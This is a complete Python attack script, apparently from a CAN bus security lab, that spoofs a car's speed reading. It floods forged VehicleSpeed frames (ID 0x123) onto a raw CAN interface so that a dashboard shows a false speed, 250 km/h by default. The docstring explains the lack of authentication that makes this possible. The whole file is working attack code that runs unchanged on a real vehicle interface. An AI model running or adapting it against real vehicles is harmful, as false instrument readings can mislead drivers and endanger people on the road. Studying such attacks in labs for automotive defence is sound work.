#!/usr/bin/env python3
"""Attack 2: spoof the vehicle speed.

The real ECU broadcasts VehicleSpeed (0x123) every 100 ms. CAN has no
authentication, so anyone on the bus can send 0x123 too. A dashboard reading
the bus cannot tell the real frame from ours: it just sees 0x123 and believes
the last value. Here we flood a fake speed.

Usage: spoof_speed.py [iface] [speed_kmh] [duration_s] [period_ms]
"""

import socket
import struct
import sys
import time

SPEED_ID = 0x123
CAN_FRAME_FMT = "=IB3x8s"


def build_frame(speed_kmh):
    raw = max(0, min(0xFFFF, round(speed_kmh / 0.01)))  # DBC: factor 0.01, Intel
    data = bytes([raw & 0xFF, (raw >> 8) & 0xFF]) + b"\x00" * 6
    return struct.pack(CAN_FRAME_FMT, SPEED_ID, 2, data)


def main():
    iface = sys.argv[1] if len(sys.argv) > 1 else "vcan0"
    speed = float(sys.argv[2]) if len(sys.argv) > 2 else 250.0
    duration = float(sys.argv[3]) if len(sys.argv) > 3 else 5.0
    period = float(sys.argv[4]) / 1000.0 if len(sys.argv) > 4 else 0.05  # 50 ms

    sock = socket.socket(socket.AF_CAN, socket.SOCK_RAW, socket.CAN_RAW)
    sock.bind((iface,))
    frame = build_frame(speed)

    print(f"[spoof] flooding 0x123 = {speed:.0f} km/h every {period*1000:.0f} ms "
          f"for {duration:.0f} s on {iface}")
    end = time.time() + duration
    n = 0
    while time.time() < end:
        sock.send(frame)
        n += 1
        time.sleep(period)
    sock.close()
    print(f"[spoof] sent {n} fake frames")


if __name__ == "__main__":
    main()
